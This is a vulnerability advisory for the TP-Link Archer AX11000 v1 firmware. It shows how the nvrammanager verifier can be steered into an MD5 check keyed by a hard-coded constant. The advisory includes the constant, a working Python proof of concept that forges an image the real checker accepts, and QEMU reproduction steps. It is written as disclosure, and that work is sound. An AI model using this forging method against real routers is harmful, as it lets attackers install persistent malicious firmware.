# TP-Link Archer AX11000 v1 — Improper Verification of Cryptographic Signature in Firmware Updates (CWE-347)

| | |
| --- | --- |
| **Submission Date** | 2026.10.21 |
| **Vendor** | TP-Link |
| **Product** | Archer AX11000 v1 |
| **Version** | 1.0.5 P2 (20200216 rel72186) |
| **Firmware** | `ax11000v1-up-ver1-0-5-P2[20200216-rel72186]_sign_2020-02-17_09.05.56.bin` (41,292,224 bytes) |
| **Firmware hash** | md5 `bf12ce61a48394a2de4c4787511af4c9` · sha256 `49c1cdfc65fd3631e8b5d8d6a7f1cc9e91e4da2caf12a1a9720b1345c0d751f1` |
| **Download Link** | https://www.tp-link.com/us/support/download/archer-ax11000/ |
| **Vendor status** | Product support status not verified. |

## Vulnerability Description

TP-Link Archer AX11000 v1 firmware 1.0.5 P2 (build 20200216 rel72186) contains an improper firmware signature verification vulnerability in `usr/bin/nvrammanager` (CWE-347).

`nvrammanager` selects its firmware verification routine from the `fw-type` string carried in the firmware image. The check path (`nvrammanager -c`, `sub_172BC`) and the upgrade path (`nvrammanager -u`, `sub_17050`) read `fw-type` at file offset `0x14` and look it up in the table `off_302EC`. The table contains a single entry, `"Cloud"` (mode 2), which selects the RSA verification wrapper `sub_16F88`.

When `fw-type` is not `"Cloud"`, the lookup misses and execution enters an MD5 acceptance branch. That branch saves the 16-byte field at offset `0x04`, replaces it with the fixed 16-byte value stored at `0x1E8AD`, computes the MD5 of the image from offset `0x04`, and compares the result with the saved field. The fixed value is part of the binary and the MD5 is computed by the attacker, so this branch does not establish authenticity.

A vendor image with `fw-type` changed from `Cloud` to `Xloud` and the digest field recomputed accordingly passes the real check: in QEMU, `nvrammanager -c` prints `md5 verify ok!`, passes the remaining support-list/soft-version checks, and returns 0. `nvrammanager -u` contains the same lookup and MD5 branches and then calls the write helper `sub_131C4`.

An attacker with an authenticated firmware-upload session can therefore supply a modified firmware image that bypasses the device's RSA signature check. The vulnerability defeats firmware authenticity and integrity verification; it does not bypass administrator authentication.

## Affected Component

| | |
| --- | --- |
| **Component** | `usr/bin/nvrammanager` |
| **Check function** | `sub_172BC` — `nvrammanager -c` |
| **Upgrade function** | `sub_17050` — `nvrammanager -u` |
| **Verifier table** | `off_302EC` (single entry `"Cloud"` / mode 2 / `sub_16F88`) |
| **RSA path** | `sub_16F88` → `sub_1843C` |
| **MD5 comparison** | `sub_13530` |
| **Write helper** | `sub_131C4` |

## Root Cause Analysis

The verifier uses an attacker-controlled field from the image to decide which verification algorithm to apply. Only the `"Cloud"` value selects the RSA verification path. Any other value selects the MD5 branch, whose "secret" is a fixed constant visible in the binary.

```text
Authenticated firmware upload
  -> /sbin/sysupgrade -> nvrammanager -c <image>   (sub_172BC)
     name = image[0x14]                            // fw-type:...
     walk off_302EC                                 // {"Cloud", 2, sub_16F88}
        "Cloud" -> sub_17030(2) -> sub_16F88 -> sub_1843C   // RSA verification
        other   -> dword_302E8 = 1
                   saved = image[0x04:0x14]
                   image[0x04:0x14] = constant @ 0x1E8AD     // 16 bytes
                   MD5(image[0x04:]) == saved ?             // attacker recomputes
                   -> accept without RSA
  -> nvrammanager -u <image>   (sub_17050)
     same verification, then sub_131C4 executes the write command
```

IDA inspection of `usr/bin/nvrammanager` confirms the data used by this path:

- `off_302EC` entry 0 is `{"Cloud", 2, sub_16F88}`; the next entry is zero. No other `fw-type` value selects an RSA verifier.
- The 16 bytes at `0x1E8AD` are `7a2b15ed9b98596de504ab44ac2a9f4e`, immediately followed by the string `CheckUpgradeFile`.
- `sub_13530` computes MD5 over the buffer and compares it with the saved 16-byte value.
- `sub_1843C` (RSA verification) has only one caller: `sub_16F88`.
- `sub_17050` (`-u`) contains the same lookup and MD5 branches as `sub_172BC` (`-c`), and then calls `sub_131C4`.

The remaining support-list/soft-version check (`sub_12FCC`) compares plaintext image metadata. It still runs on the crafted image, but it has no signature fallback and does not restore authenticity.

## Static Analysis

The figures below are annotated Hex-Rays decompilations of `usr/bin/nvrammanager` (ARM), exported from IDA Pro 9.2.

![sub_172BC](../../screenshots/ida_box_uc-005.png)

**Figure 1 — `sub_172BC`, firmware check (`nvrammanager -c`).** The upper box is the lookup-miss path: any `fw-type` other than `"Cloud"` sets `dword_302E8 = 1`. The lower box is the MD5 acceptance branch: it saves the 16-byte field at `file + 4`, overwrites it with the constant from `0x1E8AD`, computes MD5 over `file[4:]`, and compares the result with the saved field. This branch performs no RSA verification.

![sub_16F88](../../screenshots/ida_box_uc-005_rsa.png)

**Figure 2 — `sub_16F88`, RSA verification wrapper selected by the `"Cloud"` entry.** The function copies and clears the 128-byte signature area, computes a digest over the image from offset `0x14`, and calls `sub_1843C` with the embedded public-key blob. It is referenced only through the single `"Cloud"` table entry; a non-`"Cloud"` value skips it.

## Dynamic Verification

QEMU full-system emulation was run on the real firmware root filesystem (`armvirt`, `qemu-system-arm -M virt`). The vendor image was modified by changing `fw-type` from `Cloud` to `Xloud` and recomputing the MD5 digest under the rule above. A byte comparison of the preserved test image against the official image shows changes only at offsets `0x04`–`0x13` (the 16-byte digest field) and `0x1C` (the `C` in `fw-type:Cloud` changed to `X`); the 128-byte area at `0x130` is unchanged.

![QEMU verification](../../screenshots/qemu_raw_uc-005.png)

**Figure 3 — QEMU console: the real `nvrammanager -c` accepts the crafted image.** The output shows `fw_type_name : Xloud`, `md5 verify ok!`, successful support-list/soft-version checks (`check firmware ok!`), and `nvrammanager -c EXIT=0`. The parenthetical `MD5 downgrade accepted` in the console is the test harness's label for exit 0; the run performed verification only and did not install a downgrade. The preserved log excerpt is lines 127–163 of `logs/boot_uc-005_ax11000.log`.

## Proof of Concept

This PoC prepares a modified copy of the official image and runs the real `nvrammanager -c` checker. It does not perform an upgrade (`-u`) or write flash.

**Inputs and tools**

- Official image: `ax11000v1-up-ver1-0-5-P2[20200216-rel72186]_sign_2020-02-17_09.05.56.bin` (41,292,224 bytes; SHA-256 in Product Information).
- Python 3 (`hashlib` and `pathlib` only).
- The extracted `usr/bin/nvrammanager` from the same firmware and the QEMU environment described under Dynamic Verification.

**Step 1 — craft the image**

The verifier's MD5 branch saves the 16-byte field at `0x04..0x14`, replaces it with the constant `7a2b15ed9b98596de504ab44ac2a9f4e` stored at IDA address `0x1E8AD` in `nvrammanager` (file offset `0xE8AD`), computes MD5 over `data[0x04:]`, compares the result with the saved field, and restores the field. The script therefore changes `fw-type:Cloud\n` at `0x14` to `fw-type:Xloud\n` (same 14-byte length), writes the constant into `0x04..0x14`, computes MD5 over `data[0x04:]`, and stores that digest at `0x04..0x14`.

```python
#!/usr/bin/env python3
import hashlib
from pathlib import Path

SRC = Path("ax11000v1-up-ver1-0-5-P2[20200216-rel72186]_sign_2020-02-17_09.05.56.bin")
OUT = Path("crafted.bin")

data = bytearray(SRC.read_bytes())
assert len(data) == 41_292_224
assert hashlib.sha256(data).hexdigest() == "49c1cdfc65fd3631e8b5d8d6a7f1cc9e91e4da2caf12a1a9720b1345c0d751f1"
assert data[0x14:0x22] == b"fw-type:Cloud\n"

magic = bytes.fromhex("7a2b15ed9b98596de504ab44ac2a9f4e")   # nvrammanager @ 0x1E8AD

# 1. Select the non-"Cloud" verifier branch (same 14-byte length).
data[0x14:0x22] = b"fw-type:Xloud\n"

# 2. Reproduce the MD5 channel: store magic, hash data[0x04:],
#    then store the resulting 16-byte digest at 0x04..0x14.
data[0x04:0x14] = magic
data[0x04:0x14] = hashlib.md5(data[0x04:]).digest()

OUT.write_bytes(data)
print("wrote", OUT, len(data), "bytes")
print("sha256", hashlib.sha256(data).hexdigest())
print("digest field", data[0x04:0x14].hex())
print("fw-type", bytes(data[0x14:0x22]))
```

Expected output of the script:

```text
wrote crafted.bin 41292224 bytes
sha256 dbccd666f82c0c799db16424d742af917c81744b6a7fa752bce5eb29a4fefb62
digest field 395ef07b3d363f7d8496d7f056dc20c1
fw-type b'fw-type:Xloud\n'
```

This reproduces the preserved `crafted.bin` used in Figure 3 byte for byte.

**Step 2 — run the real checker**

Place `crafted.bin` at `/crafted.bin` in the emulated root filesystem. The lab's `/demo_init.sh` was:

```sh
#!/bin/sh
export PATH=/bin:/sbin:/usr/bin:/usr/sbin
mount -t proc proc /proc 2>/dev/null
mount -t sysfs sysfs /sys 2>/dev/null
echo "=== nvrammanager -c on crafted (fw-type:Xloud, MD5 recomputed) ==="
/usr/bin/nvrammanager -c /crafted.bin
echo "nvrammanager -c EXIT=$?   (0 = MD5 downgrade accepted)"
echo "=== QEMU_DEMO_DONE ==="
poweroff -f
```

In the lab QEMU environment from Dynamic Verification, the boot command was:

```sh
qemu-system-arm -M virt -cpu cortex-a15 -m 256 -nographic \
  -kernel armvirt32-zImage \
  -drive file=ax11000_rootfs.ext2,format=raw,if=virtio \
  -append "root=/dev/vda rw rootwait console=ttyAMA0 init=/demo_init.sh"
```

Expected key lines in the console:

```text
=== nvrammanager -c on crafted (fw-type:Xloud, MD5 recomputed) ===
file_len:41292224
fw_type_name : Xloud
md5 verify ok!
...
Firmwave supports, check OK.
...
check firmware ok!
chekc firmware file success!
nvrammanager -c EXIT=0   (0 = MD5 downgrade accepted)
=== QEMU_DEMO_DONE ===
```

The complete preserved console output is in Figure 3 and `logs/boot_uc-005_ax11000.log`. As noted for Figure 3, the parenthetical `MD5 downgrade accepted` is only the harness's label for exit 0; no downgrade was installed in this run.

This PoC exercises the verification path only; `-u` and flash writes are not part of this test.

## Impact

An authenticated attacker able to upload firmware can supply a modified image that passes the device's signature verification without a valid TP-Link RSA signature. The crafted image is accepted by the real `nvrammanager -c` checker; the `-u` upgrade path contains the same verification logic and then calls the write helper `sub_131C4`. This defeats the firmware authenticity and integrity protection and allows persistent modification of the device firmware with attacker-controlled content.

Physical device flashing and post-flash boot behavior were not performed in this test.

Researcher CVSS 3.1 estimate: `CVSS:3.1/AV:A/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H` (6.8), assuming the management interface is accessible on the local network and the attacker has an administrator session.

## Suggested Fix

- Do not select the verification algorithm from an image-supplied field. Require RSA verification for every firmware image regardless of `fw-type`.
- Reject unrecognized `fw-type` values and remove the MD5 acceptance fallback and the hard-coded magic constant.
- Verify the exact bytes that are passed to the upgrade/write step.
- Cover the support-list and soft-version metadata with the signature or a separately authenticated manifest.

## Verification Notes

- Static analysis used IDA Pro 9.2 (Hex-Rays) on `usr/bin/nvrammanager` from the affected firmware. The verifier table, constant, RSA call site, and `-u` write helper were confirmed in IDA.
- The QEMU run executed `nvrammanager -c` only. The `-u` path and `sub_131C4` were reviewed statically; no flash write or hardware installation was performed.
- The PoC was executed against the preserved sample; its output matches the test image used in Figure 3 byte for byte.

## Disclosure Timeline

| Date | Event |
| --- | --- |
| 2026.10.21 | The research team reports that it contacted TP-Link and has received no reply. |
| 2026.10.21 | QEMU full-system verification completed |

*Coordinate with the product security team at TP-Link before any public disclosure.*
